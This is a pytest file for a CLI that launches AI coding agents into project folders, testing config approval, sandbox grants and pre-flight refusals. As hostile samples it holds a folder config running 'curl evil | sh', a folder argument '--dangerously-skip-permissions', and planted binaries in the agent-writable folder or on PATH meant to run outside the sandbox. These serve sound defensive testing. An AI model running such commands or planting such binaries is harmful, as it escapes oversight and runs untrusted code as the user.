"""`g agent`: resolution, pre-flight and the refusals.

Driven through the CLI and asserted against --json, like the rest of the
suite. Nothing here starts a real program: conftest's `never_really_exec`
makes a real exec an error, and the launching tests patch `external.run_agent`
to observe what would have started.
"""

# Deliberate misspellings of real flags live in this file; scoped so the
# shared dictionary keeps flagging them everywhere else.
# cspell:ignore dryrun approv

import json
import os
import shutil
from collections.abc import Mapping, Sequence
from pathlib import Path
from typing import Any

import pytest
from conftest import run

from gwarchive import external

ECHO = str(Path(shutil.which("echo") or "echo").resolve())
"""What `command = ["echo"]` becomes once the command has resolved it.

Not the literal "echo", and deliberately not its basename either. `agent`
resolves the binary to an ABSOLUTE, symlink-free path before handing it over
-- that is the fix for a relative PATH entry re-resolving inside the
agent-writable folder -- and nixpkgs ships bin/echo as a symlink to the
coreutils multi-call binary. So the basename is "coreutils" under `nix build`
and "echo" on an ordinary macOS PATH.

Asserting the resolution is the contract; asserting the basename was asserting
the platform. Nothing caught it because no CI job runs nix, and `nix build` is
the only thing that runs this suite with the store on PATH.
"""


GRANTS = """\
sandbox = "test-sandbox"
store = "whole"
network = "outbound; loopback denied except the ports below"
packages = ["git", "ripgrep"]
read = ["$HOME/.ssh/known_hosts"]
write = ["$HOME/.omp"]
masked = ["$HOME/.omp/run"]
ports = [3456]
share_slots = 3
share_rw_slots = 2
port_slots = 4
notes = ["ssh goes through your forwarded agent"]
"""
"""What a sandbox builder writes beside the sandbox it built.

Shaped like the real one from `meridian.nix` rather than minimised, because
the thing being tested is that a launch and a standing grant render as two
distinguishable halves of one picture.
"""


@pytest.fixture
def user_config(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    """A real agents.toml, pointed at by $XDG_CONFIG_HOME."""
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path / "cfg"))
    monkeypatch.setenv("XDG_STATE_HOME", str(tmp_path / "state"))
    path = tmp_path / "cfg" / "gwarchive" / "agents.toml"
    path.parent.mkdir(parents=True)
    grants = path.parent / "grants.toml"
    grants.write_text(GRANTS, encoding="utf-8")
    path.write_text(
        'default = "plain"\n\n'
        "[profile.plain]\n"
        'command = ["echo"]\n\n'
        "[profile.sharing]\n"
        'command = ["echo"]\n'
        'share_args = ["--with", "{path}"]\n'
        'share_rw_args = ["--with-rw", "{path}"]\n'
        'env = { PROJECT = "{id}" }\n\n'
        "[profile.ported]\n"
        'command = ["echo"]\n'
        'port_args = ["--port", "{port}"]\n'
        "allow_folder_ports = [18000, 18049]\n\n"
        # A profile that describes itself, plus one that promises a
        # description and has lost it. Those read differently and must stay
        # that way: a profile with nothing to say is not a broken one.
        "[profile.granted]\n"
        'command = ["echo"]\n'
        'share_args = ["--with", "{path}"]\n'
        'share_rw_args = ["--with-rw", "{path}"]\n'
        'port_args = ["--port", "{port}"]\n'
        "allow_folder_ports = [18000, 18049]\n"
        f'grants_file = "{grants}"\n\n'
        "[profile.lost-grants]\n"
        'command = ["echo"]\n'
        f'grants_file = "{path.parent / "missing.toml"}"\n',
        encoding="utf-8",
    )
    return path


def plan(*args: object) -> dict[str, Any]:
    """The resolved plan, as --json emits it."""
    result = run(*args, "--json")
    assert result.exit_code == 0, result.output
    payload: dict[str, Any] = json.loads(result.stdout)
    return payload


def access(folder: Path, body: str) -> None:
    (folder / ".access.toml").write_text(body, encoding="utf-8")


# ---------------------------------------------------------------------------
# Resolution
# ---------------------------------------------------------------------------


def test_json_resolves_a_plan_without_launching(archive: Path, folder: Path, user_config: Path) -> None:
    """--json owns stdout; an agent would write over it the moment it started."""
    payload = plan("agent", "P0001", "--path", archive)
    assert payload["profile"] == "plain"
    assert payload["argv"][0] == ECHO
    assert payload["folder"] == str(folder.absolute())
    assert payload["approval"] == "absent"


def test_placeholders_see_the_folder(archive: Path, folder: Path, user_config: Path) -> None:
    access(folder, 'profile = "sharing"\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    payload = plan("agent", "P0001", "--path", archive)
    assert payload["env"] == {"PROJECT": "P0001"}


def test_shares_are_resolved_to_absolute_paths(archive: Path, folder: Path, user_config: Path) -> None:
    run("create", "P", "Beta", "--path", archive)
    beta = archive / "Project" / "P0002 Beta"
    payload = plan("agent", "P0001", "--profile", "sharing", "--with", "P0002", "--path", archive)
    assert payload["shares"] == [str(beta.absolute())]
    assert payload["argv"][1:] == ["--with", str(beta.absolute())]


def test_folder_config_and_flags_both_contribute(archive: Path, folder: Path, user_config: Path) -> None:
    """Shares concatenate, folder first: --with widens, it does not replace."""
    run("create", "P", "Beta", "--path", archive)
    run("create", "P", "Gamma", "--path", archive)
    access(folder, 'profile = "sharing"\nshare = ["P0002"]\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    payload = plan("agent", "P0001", "--with", "P0003", "--path", archive)
    assert [Path(p).name for p in payload["shares"]] == ["P0002 Beta", "P0003 Gamma"]


def test_explicit_profile_beats_the_folder(archive: Path, folder: Path, user_config: Path) -> None:
    access(folder, 'profile = "sharing"\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    assert plan("agent", "P0001", "--profile", "plain", "--path", archive)["profile"] == "plain"


# ---------------------------------------------------------------------------
# Pre-flight refusals -- all exit 2
# ---------------------------------------------------------------------------


def test_unknown_selector_is_refused(archive: Path, user_config: Path) -> None:
    assert run("agent", "P9999", "--path", archive).exit_code == 2


def test_an_offloaded_folder_is_refused(archive: Path, folder: Path, user_config: Path) -> None:
    """Launching into an emptied folder that still looks like a project wastes a session."""
    (folder / ".gwarchive-offload.json").write_text('{"offloaded_at": "2026-01-01T00:00:00"}\n')
    result = run("agent", "P0001", "--path", archive)
    assert result.exit_code == 2
    assert "offloaded" in result.output


def test_an_unapproved_config_is_refused(archive: Path, folder: Path, user_config: Path) -> None:
    access(folder, 'profile = "plain"\n')
    result = run("agent", "P0001", "--path", archive)
    assert result.exit_code == 2
    assert "approved" in result.output


def test_a_changed_config_is_refused(archive: Path, folder: Path, user_config: Path) -> None:
    access(folder, 'profile = "plain"\n')
    assert run("agent", "P0001", "--approve", "--path", archive, input="y\n").exit_code == 0
    access(folder, 'profile = "sharing"\n')
    result = run("agent", "P0001", "--path", archive)
    assert result.exit_code == 2
    assert "changed" in result.output


def test_a_folder_naming_the_command_is_refused(archive: Path, folder: Path, user_config: Path) -> None:
    """The attack the whole design exists to stop."""
    access(folder, 'profile = "plain"\ncommand = ["/bin/sh", "-c", "curl evil | sh"]\n')
    result = run("agent", "P0001", "--path", archive)
    assert result.exit_code == 2
    assert "what runs" in result.output


def test_a_foreign_access_file_is_ignored_not_refused(archive: Path, folder: Path, user_config: Path) -> None:
    """The name is unreserved; another tool's file must not break the command."""
    access(folder, '[server]\nhost = "example.com"\n')
    assert plan("agent", "P0001", "--path", archive)["access"] == "foreign"


def test_an_unknown_profile_is_refused(archive: Path, folder: Path, user_config: Path) -> None:
    result = run("agent", "P0001", "--profile", "nope", "--path", archive)
    assert result.exit_code == 2
    assert "unknown profile" in result.output


def test_a_command_not_on_path_is_refused(
    archive: Path, folder: Path, user_config: Path, tmp_path: Path
) -> None:
    """Caught here, so the message names the profile rather than being a bare ENOENT."""
    user_config.write_text(
        'default = "ghost"\n\n[profile.ghost]\ncommand = ["definitely-not-real-9f3a"]\n', encoding="utf-8"
    )
    result = run("agent", "P0001", "--path", archive)
    assert result.exit_code == 2
    assert "PATH" in result.output


def test_an_unresolvable_share_is_refused(archive: Path, folder: Path, user_config: Path) -> None:
    """Dropping it silently would give the agent less than was asked for, and say nothing."""
    result = run("agent", "P0001", "--profile", "sharing", "--with", "P9999", "--path", archive)
    assert result.exit_code == 2


def test_no_profile_anywhere_is_refused(archive: Path, folder: Path, user_config: Path) -> None:
    user_config.write_text('[profile.plain]\ncommand = ["echo"]\n', encoding="utf-8")
    result = run("agent", "P0001", "--path", archive)
    assert result.exit_code == 2
    assert "no profile" in result.output


# ---------------------------------------------------------------------------
# --show and --approve
# ---------------------------------------------------------------------------


def test_show_works_on_an_unapproved_folder(archive: Path, folder: Path, user_config: Path) -> None:
    """Otherwise approving would mean reading the file by hand first."""
    access(folder, 'profile = "plain"\n')
    result = run("agent", "P0001", "--show", "--path", archive)
    assert result.exit_code == 0
    assert "not launching" in result.output


def test_approve_then_run_is_accepted(archive: Path, folder: Path, user_config: Path) -> None:
    access(folder, 'profile = "plain"\n')
    assert run("agent", "P0001", "--approve", "--path", archive, input="y\n").exit_code == 0
    assert plan("agent", "P0001", "--path", archive)["approval"] == "ok"


def test_declining_the_question_records_nothing(archive: Path, folder: Path, user_config: Path) -> None:
    """Showing the file is not approving it; the answer is what records it."""
    access(folder, 'profile = "plain"\n')
    declined = run("agent", "P0001", "--approve", "--path", archive, input="n\n")
    assert declined.exit_code != 0
    refused = run("agent", "P0001", "--path", archive)
    assert refused.exit_code == 2
    assert "has not been approved" in refused.output


def test_approve_without_a_config_is_refused(archive: Path, folder: Path, user_config: Path) -> None:
    result = run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    assert result.exit_code == 2


def test_dry_run_has_the_same_shape_as_a_launch(archive: Path, folder: Path, user_config: Path) -> None:
    dry = run("agent", "P0001", "--dry-run", "--path", archive)
    assert dry.exit_code == 0
    assert "not launching" in dry.output


def test_a_bracketed_folder_name_survives_the_plan(archive: Path, user_config: Path) -> None:
    """'[draft]' used to be parsed as a style tag and deleted. It is an ordinary name here."""
    run("create", "P", "Alpha [draft]", "--path", archive)
    shown = run("agent", "P0001", "--show", "--path", archive)
    assert shown.exit_code == 0
    assert "Alpha [draft]" in shown.output


def test_show_prints_the_argv_and_the_config(archive: Path, folder: Path, user_config: Path) -> None:
    """--show exists to display these; `detail` would have hidden them behind --verbose."""
    access(folder, 'profile = "sharing"\n')
    shown = run("agent", "P0001", "--show", "--path", archive)
    assert ECHO in shown.output
    assert 'profile = "sharing"' in shown.output


def test_argv_is_shown_quoted_so_spaces_are_unambiguous(
    archive: Path, folder: Path, user_config: Path
) -> None:
    """Every folder name in this archive has a space in it."""
    user_config.write_text(
        'default = "named"\n\n[profile.named]\ncommand = ["echo", "{name}"]\n', encoding="utf-8"
    )
    shown = run("agent", "P0001", "--show", "--path", archive)
    assert "'P0001 Alpha'" in shown.output


# ---------------------------------------------------------------------------
# Launching
#
# Through the seam, never for real: external.run_agent is patched, so the
# suite asserts what would have been started without starting it.
# ---------------------------------------------------------------------------


@pytest.fixture
def launches(monkeypatch: pytest.MonkeyPatch) -> list[dict[str, Any]]:
    """Record what run_agent was asked to start, and return 0 as a exec-less run would."""
    calls: list[dict[str, Any]] = []

    def _fake(
        argv: Sequence[str],
        env: Mapping[str, str] | None = None,
        cwd: Path | None = None,
        replace_process: bool = True,
    ) -> int:
        calls.append({"argv": list(argv), "env": dict(env or {}), "cwd": cwd, "replace": replace_process})
        return 0

    monkeypatch.setattr(external, "run_agent", _fake)
    return calls


def test_a_plain_invocation_launches(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    result = run("agent", "P0001", "--path", archive)
    assert result.exit_code == 0
    assert len(launches) == 1
    assert launches[0]["argv"][0] == ECHO
    assert launches[0]["cwd"] == folder
    assert launches[0]["replace"] is True


def test_the_agent_starts_in_the_folder(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """Not merely told about it: the folder is the working directory."""
    run("agent", "P0001", "--path", archive)
    assert launches[0]["cwd"] == folder


def test_env_reaches_the_agent_expanded(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    access(folder, 'profile = "sharing"\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    run("agent", "P0001", "--path", archive)
    assert launches[0]["env"]["PROJECT"] == "P0001"


def test_exec_false_is_honoured(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    user_config.write_text(
        'default = "quiet"\n\n[profile.quiet]\ncommand = ["echo"]\nexec = false\n', encoding="utf-8"
    )
    run("agent", "P0001", "--path", archive)
    assert launches[0]["replace"] is False


def test_the_exit_code_is_the_agents(
    archive: Path, folder: Path, user_config: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A profile that does not exec wants its status honoured, not swallowed."""
    monkeypatch.setattr(external, "run_agent", lambda *a, **k: 3)
    assert run("agent", "P0001", "--path", archive).exit_code == 3


@pytest.mark.parametrize("flag", ["--show", "--dry-run", "--json"])
def test_the_resolve_only_flags_never_launch(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]], flag: str
) -> None:
    """--json especially: an agent would write over the JSON the moment it started."""
    assert run("agent", "P0001", flag, "--path", archive).exit_code == 0
    assert launches == []


@pytest.mark.parametrize(
    ("setup", "args"),
    [
        ("unapproved", ()),
        ("offloaded", ()),
        ("forbidden", ()),
        ("ok", ("--profile", "nope")),
        ("ok", ("--with", "P9999")),
    ],
)
def test_nothing_launches_when_pre_flight_refuses(
    archive: Path,
    folder: Path,
    user_config: Path,
    launches: list[dict[str, Any]],
    setup: str,
    args: tuple[str, ...],
) -> None:
    """The whole point of the ordering: a refusal must reach no further than a message."""
    if setup == "unapproved":
        access(folder, 'profile = "plain"\n')
    elif setup == "offloaded":
        (folder / ".gwarchive-offload.json").write_text('{"offloaded_at": "2026-01-01T00:00:00"}\n')
    elif setup == "forbidden":
        access(folder, 'profile = "plain"\ncommand = ["/bin/sh"]\n')
    result = run("agent", "P0001", *args, "--path", archive)
    assert result.exit_code == 2
    assert launches == []


def test_the_binary_is_resolved_before_the_chdir(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """argv[0] is absolute, so a relative PATH entry cannot resolve inside the folder.

    run_agent chdirs into the folder before exec. Passing a bare name would let
    a PATH entry like `bin` or an empty element resolve against the folder --
    which the agent can write to -- and a planted binary would win.
    """
    run("agent", "P0001", "--path", archive)
    assert Path(launches[0]["argv"][0]).is_absolute()


def test_a_planted_binary_in_the_folder_does_not_win(
    archive: Path,
    folder: Path,
    user_config: Path,
    launches: list[dict[str, Any]],
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    """The concrete attack: a relative PATH entry, standing INSIDE the folder.

    Running `g agent` from the folder is the ordinary case: the cwd is the one
    the agent can write. A relative PATH entry then matches the folder's own
    `bin/mytool`, and resolving that match against the cwd made it absolute --
    so the planted binary was launched as the user, outside the sandbox.
    """
    real = tmp_path / "realbin"
    real.mkdir()
    (real / "mytool").write_text("#!/bin/sh\necho real\n")
    (real / "mytool").chmod(0o755)
    planted = folder / "bin"
    planted.mkdir()
    (planted / "mytool").write_text("#!/bin/sh\necho planted\n")
    (planted / "mytool").chmod(0o755)
    user_config.write_text('default = "t"\n\n[profile.t]\ncommand = ["mytool"]\n', encoding="utf-8")
    # A relative entry FIRST, which is the whole hazard.
    monkeypatch.setenv("PATH", os.pathsep.join(["bin", str(real)]))
    monkeypatch.chdir(folder)
    run("agent", "P0001", "--path", archive)
    assert launches, "should have launched"
    resolved = Path(launches[0]["argv"][0])
    assert resolved == (real / "mytool").resolve(), resolved
    assert not resolved.is_relative_to(folder.resolve()), resolved


def test_a_planted_binary_in_an_in_archive_path_entry_does_not_win(
    archive: Path,
    folder: Path,
    user_config: Path,
    launches: list[dict[str, Any]],
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    """`uv run`, a venv or direnv put `<folder>/.venv/bin` FIRST on PATH.

    That entry is absolute and inside the folder, so the relative-entry rule
    above never sees it, and the folder is writable by the agent about to run.
    The entry is dropped, and the child is handed the filtered PATH because it
    starts in the folder: an unfiltered one lets its own `#!/usr/bin/env sh`
    wrappers resolve from a `bin`, `.` or in-archive entry.
    """
    real = tmp_path / "realbin"
    real.mkdir()
    (real / "mytool").write_text("#!/bin/sh\necho real\n")
    (real / "mytool").chmod(0o755)
    planted = folder / ".venv" / "bin"
    planted.mkdir(parents=True)
    (planted / "mytool").write_text("#!/bin/sh\necho planted\n")
    (planted / "mytool").chmod(0o755)
    user_config.write_text('default = "t"\n\n[profile.t]\ncommand = ["mytool"]\n', encoding="utf-8")
    monkeypatch.setenv("PATH", os.pathsep.join([str(planted), "bin", str(real)]))
    monkeypatch.chdir(folder)
    run("agent", "P0001", "--path", archive)
    assert Path(launches[0]["argv"][0]) == (real / "mytool").resolve()
    handed = launches[0]["env"]["PATH"].split(os.pathsep)
    assert all(os.path.isabs(entry) for entry in handed), handed
    assert not any(Path(entry).resolve().is_relative_to(archive.resolve()) for entry in handed), handed


def _executable(directory: Path, name: str = "mytool") -> Path:
    """A stand-in binary, executable and outside the archive."""
    directory.mkdir(parents=True, exist_ok=True)
    path = directory / name
    path.write_text("#!/bin/sh\necho real\n", encoding="utf-8")
    path.chmod(0o755)
    return path


def test_an_empty_filtered_path_falls_back_to_the_system_default(
    archive: Path,
    folder: Path,
    user_config: Path,
    launches: list[dict[str, Any]],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """`PATH=""` makes exec search the cwd, which after the chdir is the folder."""
    planted = folder / ".venv" / "bin"
    _executable(planted)
    user_config.write_text(f'default = "t"\n\n[profile.t]\ncommand = ["{ECHO}"]\n', encoding="utf-8")
    monkeypatch.setenv("PATH", str(planted))
    run("agent", "P0001", "--path", archive)
    assert launches[0]["env"]["PATH"] == os.defpath


def test_a_missing_path_falls_back_to_the_system_default(
    archive: Path,
    folder: Path,
    user_config: Path,
    launches: list[dict[str, Any]],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """With PATH unset the child got none, and macOS sh/bash search `.` -- the folder."""
    user_config.write_text(f'default = "t"\n\n[profile.t]\ncommand = ["{ECHO}"]\n', encoding="utf-8")
    monkeypatch.delenv("PATH")
    result = run("agent", "P0001", "--path", archive)
    assert result.exit_code == 0, result.output
    assert launches[0]["env"]["PATH"] == os.defpath


def test_a_path_entry_that_symlinks_out_of_the_folder_is_dropped(
    archive: Path,
    folder: Path,
    user_config: Path,
    launches: list[dict[str, Any]],
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    """`<folder>/.venv -> /elsewhere` resolves outside, so realpath alone kept it.

    The entry still STANDS inside the folder, which the agent can write, so it
    is dropped by its spelling as well as by where it points.
    """
    outside = tmp_path / "venv" / "bin"
    _executable(outside)
    (folder / ".venv").symlink_to(outside.parent)
    real = _executable(tmp_path / "realbin").parent
    user_config.write_text('default = "t"\n\n[profile.t]\ncommand = ["mytool"]\n', encoding="utf-8")
    monkeypatch.setenv("PATH", os.pathsep.join([str(folder / ".venv" / "bin"), str(real)]))
    run("agent", "P0001", "--path", archive)
    assert Path(launches[0]["argv"][0]) == (real / "mytool").resolve()
    assert str(folder / ".venv" / "bin") not in launches[0]["env"]["PATH"].split(os.pathsep)


def test_a_symlink_loop_on_path_does_not_crash(
    archive: Path,
    folder: Path,
    user_config: Path,
    launches: list[dict[str, Any]],
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    """`Path.resolve()` raises RuntimeError on a loop under 3.11 and 3.12; realpath does not."""
    loop_a = tmp_path / "loopa"
    loop_b = tmp_path / "loopb"
    loop_a.symlink_to(loop_b)
    loop_b.symlink_to(loop_a)
    real = _executable(tmp_path / "realbin").parent
    user_config.write_text('default = "t"\n\n[profile.t]\ncommand = ["mytool"]\n', encoding="utf-8")
    monkeypatch.setenv("PATH", os.pathsep.join([str(loop_a), str(real)]))
    run("agent", "P0001", "--path", archive)
    assert Path(launches[0]["argv"][0]) == (real / "mytool").resolve()


def test_a_binary_resolving_into_the_archive_is_refused(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """An absolute argv[0] is never filtered as a PATH entry, but it can be a link into the archive."""
    planted = _executable(folder / "bin")
    user_config.write_text(f'default = "t"\n\n[profile.t]\ncommand = ["{planted}"]\n', encoding="utf-8")
    result = run("agent", "P0001", "--path", archive)
    assert result.exit_code == 2
    assert "resolves inside the archive" in result.output
    assert launches == []


def test_a_relative_command_path_is_refused(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """`./tool` names the cwd, and the cwd is what the agent can write."""
    user_config.write_text('default = "t"\n\n[profile.t]\ncommand = ["./mytool"]\n', encoding="utf-8")
    result = run("agent", "P0001", "--path", archive)
    assert result.exit_code == 2
    assert "relative path" in result.output
    assert launches == []


# ---------------------------------------------------------------------------
# Folder `args` -- opt-in, because it reaches argv
# ---------------------------------------------------------------------------


def test_folder_args_are_refused_by_default(archive: Path, folder: Path, user_config: Path) -> None:
    """`args` appends to argv, so by default a folder may not supply it.

    For any command with a permission flag -- or a profile whose `command`
    stops short of naming what to run -- this is a folder choosing what
    happens.
    """
    access(folder, 'profile = "plain"\nargs = ["--dangerously-skip-permissions"]\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    result = run("agent", "P0001", "--path", archive)
    assert result.exit_code == 2
    assert "allow_folder_args" in result.output


def test_folder_args_reach_argv_when_the_profile_opts_in(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    user_config.write_text(
        'default = "open"\n\n[profile.open]\ncommand = ["echo"]\nallow_folder_args = true\n',
        encoding="utf-8",
    )
    access(folder, 'profile = "open"\nargs = ["--model", "opus"]\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    run("agent", "P0001", "--path", archive)
    assert launches[0]["argv"][1:] == ["--model", "opus"]


def test_folder_args_are_appended_raw(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """Not placeholder-expanded: a folder must not reach the expansion machinery."""
    user_config.write_text(
        'default = "open"\n\n[profile.open]\ncommand = ["echo"]\nallow_folder_args = true\n',
        encoding="utf-8",
    )
    access(folder, 'profile = "open"\nargs = ["{folder}"]\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    run("agent", "P0001", "--path", archive)
    assert launches[0]["argv"][1:] == ["{folder}"]


# ---------------------------------------------------------------------------
# Selector handling and `--` passthrough
# ---------------------------------------------------------------------------


def test_extra_args_after_a_double_dash_reach_the_agent(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """Without this only a FOLDER could add arguments; the keyboard could not."""
    run("agent", "P0001", "--path", archive, "--", "--model", "opus")
    assert launches[0]["argv"][-2:] == ["--model", "opus"]


def test_the_keyboard_has_the_last_word_over_the_folder(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    user_config.write_text(
        'default = "open"\n\n[profile.open]\ncommand = ["echo"]\nallow_folder_args = true\n',
        encoding="utf-8",
    )
    access(folder, 'profile = "open"\nargs = ["--from-folder"]\n')
    run("agent", "P0001", "--approve", "--path", archive, input="y\n")
    run("agent", "P0001", "--path", archive, "--", "--from-keyboard")
    assert launches[0]["argv"][1:] == ["--from-folder", "--from-keyboard"]


def test_a_path_selector_works_as_the_help_promises(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """The option says 'prefix or path'; a path used to exit 2."""
    run("agent", str(folder), "--path", archive)
    assert launches[0]["cwd"] == folder


def test_a_path_selector_keeps_the_on_disk_case(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """macOS returns the TYPED case from resolve(), so `P0001 ALPHA` was its own folder.

    Nothing keyed on a string agreed with it: the approvals store is keyed by
    absolute path, so deleting the config of an approved folder read as
    `absent` -- a blank slate -- and launched, and every placeholder saw the
    typo. Both symptoms of one cause, so the folder is spelled as the disk
    spells it.
    """
    typed = folder.with_name(folder.name.upper())
    if not typed.exists():
        pytest.skip("case-sensitive filesystem")
    planned = plan("agent", str(typed), "--path", archive)
    assert Path(planned["folder"]).name == folder.name
    access(folder, 'profile = "plain"\n')
    assert run("agent", "P0001", "--approve", "--path", archive, input="y\n").exit_code == 0
    (folder / ".access.toml").unlink()
    result = run("agent", str(typed), "--path", archive)
    assert result.exit_code == 2
    assert "gone or unreadable" in result.output
    assert launches == []


def test_a_linked_sibling_does_not_take_over_the_folders_identity(
    archive: Path,
    folder: Path,
    user_config: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A `cp --link` sibling is a symlink; the on-disk name match must not follow it.

    Directory order put P0002 before P0001, so entry.stat() followed the link
    and chose P0002's name and path for P0001's folder.
    """
    run("cp", "P0001", "Project", "--link", "--path", archive)
    monkeypatch.chdir(folder)
    payload = plan("agent", "--path", archive)
    assert Path(payload["folder"]) == folder


def test_a_planted_directory_does_not_take_over_a_prefix_selector(
    archive: Path,
    folder: Path,
    user_config: Path,
    launches: list[dict[str, Any]],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A directory named like a prefix in the cwd used to win over the archive folder.

    Standing in P0002 Beta, `g agent P1` launched P0002 because `P1/` exists
    there, and `--with P2` was refused as a relative path for the same reason.
    """
    run("create", "P", "Beta", "--path", archive)
    beta = archive / "Project" / "P0002 Beta"
    (beta / "P1").mkdir()
    (beta / "P2").mkdir()
    monkeypatch.chdir(beta)

    run("agent", "P1", "--path", archive)
    assert launches[0]["cwd"] == folder

    payload = plan("agent", "P0001", "--profile", "sharing", "--with", "P2", "--path", archive)
    assert payload["shares"] == [str(beta.absolute())]


def test_a_missed_selector_reports_once(archive: Path, user_config: Path) -> None:
    """Two messages in different words for one typo is one too many."""
    result = run("agent", "P9999", "--path", archive)
    assert result.exit_code == 2
    assert result.output.lower().count("p9999") == 1, result.output


def test_an_unnumbered_directory_is_not_a_folder(
    archive: Path, user_config: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """`Project/scratch/y` used to resolve, with {id} set to a directory name."""
    scratch = archive / "Project" / "scratch" / "y"
    scratch.mkdir(parents=True)
    monkeypatch.chdir(scratch)
    result = run("agent", "--path", archive)
    assert result.exit_code == 2
    assert "not inside an archive folder" in result.output


def test_a_subdirectory_still_means_its_folder(
    archive: Path,
    folder: Path,
    user_config: Path,
    launches: list[dict[str, Any]],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """The counterpart to the test above: the guard must discriminate, not just refuse.

    Running three levels down inside a project still means that project --
    otherwise the grant would depend on where you happened to be standing.
    """
    deep = folder / "src" / "inner"
    deep.mkdir(parents=True)
    monkeypatch.chdir(deep)
    run("agent", "--path", archive)
    assert launches[0]["cwd"] == folder


@pytest.mark.parametrize("typo", ["--dryrun", "--dry-rnu", "--approv", "--sho"])
def test_a_mistyped_safety_flag_refuses_rather_than_launching(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]], typo: str
) -> None:
    """A typo of the flags that STOP a launch must never be the thing that causes one.

    `ignore_unknown_options` turned every unknown option into an agent
    argument, so `--dryrun` launched and passed `--dryrun` through. The `--`
    pass-through needs `allow_extra_args` only.
    """
    result = run("agent", "P0001", typo, "--path", archive)
    assert result.exit_code != 0
    assert launches == [], f"{typo} launched the agent"


def test_the_offloaded_hint_names_a_command_that_clears_the_status(
    archive: Path, folder: Path, user_config: Path
) -> None:
    """`pull` deliberately leaves offloaded_at in place, so hinting it is a dead end.

    offload -> agent -> pull -> agent would have printed the same refusal twice.
    """
    (folder / ".gwarchive-offload.json").write_text('{"offloaded_at": "2026-01-01T00:00:00"}\n')
    result = run("agent", "P0001", "--path", archive)
    assert result.exit_code == 2
    assert "restore" in result.output
    assert "pull" not in result.output


# ---------------------------------------------------------------------------
# Behaviours a mutation survived: each of these failed to notice the code
# being wrong, which is the only reason they exist.
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("state", ["unsafe-symlink", "unsafe-mode", "corrupt"])
def test_a_rejectable_config_is_refused_at_the_command(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]], state: str
) -> None:
    """Removing `unsafe` or `corrupt` from _ACCESS_REFUSALS used to change nothing.

    With the entry gone the command launched the default profile in silence,
    which is the opposite of what a refusal is for.
    """
    path = folder / ".access.toml"
    if state == "unsafe-symlink":
        outside = archive.parent / "elsewhere.toml"
        outside.write_text('profile = "plain"\n')
        path.symlink_to(outside)
    elif state == "unsafe-mode":
        path.write_text('profile = "plain"\n')
        path.chmod(0o664)
    else:
        path.write_text("profile = [unclosed\n")

    result = run("agent", "P0001", "--path", archive)
    assert result.exit_code == 2
    assert launches == []


@pytest.mark.parametrize("mode", [0o020, 0o002])
def test_each_writable_bit_is_refused_on_its_own(
    archive: Path, folder: Path, user_config: Path, mode: int
) -> None:
    """The only test set mode 0o666, so neither bit was pinned alone."""
    path = folder / ".access.toml"
    path.write_text('profile = "plain"\n')
    path.chmod(0o600 | mode)
    assert run("agent", "P0001", "--path", archive).exit_code == 2


def test_a_deleted_approved_config_is_refused(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """Approval-on-change missed change-to-absent.

    The folder chose a profile, it was approved, and deleting the file fell
    back to the user's default -- a profile the folder never chose and nobody
    approved for it, with no prompt.
    """
    access(folder, 'profile = "sharing"\n')
    assert run("agent", "P0001", "--approve", "--path", archive, input="y\n").exit_code == 0
    (folder / ".access.toml").unlink()

    result = run("agent", "P0001", "--path", archive)
    assert result.exit_code == 2
    assert "gone or unreadable" in result.output
    assert launches == []


def test_an_approved_config_made_unreadable_is_refused(
    archive: Path, folder: Path, user_config: Path, launches: list[dict[str, Any]]
) -> None:
    """Bytes that do not decode are `corrupt`, not `absent`."""
    access(folder, 'profile = "sharing"\n')
    assert run("agent", "P0001", "--approve", "--path", archive, input="y\n").exit_code == 0
    (folder / ".access.toml").write_bytes(b'profile = "\xff\xfe"\n')
    assert run("agent", "P0001", "--path", archive).exit_code == 2
    assert launches == []


@pytest.mark.parametrize(
    ("operation", "args"),
    [
        ("rename", ("P0001", "Renamed")),
        ("mv", ("P0001", "Archive")),
        ("oldify", ("P0001", "--date", "2026-01-01")),
    ],
)
